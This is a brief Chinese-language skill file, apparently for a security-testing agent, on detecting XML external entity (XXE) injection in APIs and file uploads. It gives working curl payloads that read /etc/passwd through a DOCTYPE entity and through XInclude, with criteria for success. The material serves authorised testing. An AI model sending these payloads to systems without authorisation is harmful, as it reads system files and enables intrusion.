---
name: xxe
description: "XML 外部实体注入 XXE 检测"
---

# XXE 实体注入检测

- **必须配对 XML Content-Type**：JSON 接口可尝试把 `Content-Type` 改为 `application/xml` 或 `text/xml`；上传/解析点注意 SVG、DOCX、XLSX、SOAP。
- **DOCTYPE 被拦换 XInclude**：若无回显且无外网可控回调，只报告「存在 XML 解析行为」，不盲打。

```bash
curl -s -m 10 -X POST "http://<HOST>:<PORT>/<XML_API>" -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
XML
# XInclude 备选（DOCTYPE 被过滤时）：
curl -s -m 10 -X POST "http://<HOST>:<PORT>/<XML_API>" -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
XML
```
- **判据**：响应体直接返回 `/etc/passwd` 等目标文件内容，或可控带外端收到实体回调。

